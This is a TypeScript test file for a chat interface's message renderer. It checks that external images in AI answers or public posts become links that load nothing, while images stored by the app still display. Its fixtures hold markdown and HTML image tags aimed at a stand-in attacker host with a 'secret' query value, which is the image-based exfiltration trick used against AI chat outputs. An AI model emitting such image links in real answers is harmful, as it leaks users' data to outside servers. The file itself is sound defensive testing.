// @vitest-environment jsdom
import { renderToStaticMarkup } from "react-dom/server";
import { NextIntlClientProvider } from "next-intl";
import { describe, expect, it } from "vitest";
import messages from "@/messages/en.json";
import { MessageResponse } from "@/components/ai-elements/message";

function render(markdown: string): HTMLElement {
  const host = document.createElement("div");
  host.innerHTML = renderToStaticMarkup(
    <NextIntlClientProvider locale="en" messages={messages}>
      <MessageResponse>{markdown}</MessageResponse>
    </NextIntlClientProvider>,
  );
  return host;
}

// A Numo answer or a public post must not load an image from a server its
// author chose (MIN-1106).
describe("images in a Numo answer or a public post", () => {
  it("turns an external image into a link that loads nothing", () => {
    const host = render("Done ![chart](https://attacker.example/p.png?d=secret)");
    expect(host.querySelector("img")).toBeNull();
    const link = host.querySelector("a[href^='https://attacker.example']");
    expect(link?.textContent).toBe("chart");
  });

  it("turns raw HTML images into links too", () => {
    const host = render('<img src="https://attacker.example/p.png?d=secret" alt="x">');
    expect(host.querySelector("img[src^='https://attacker']")).toBeNull();
  });

  it("still shows an image minddy stores", () => {
    const host = render("![shot](/api/attachments/file?path=projects%2Fp%2Fa.png)");
    expect(host.querySelector("img")?.getAttribute("src")).toBe("/api/attachments/file?path=projects%2Fp%2Fa.png");
  });
});
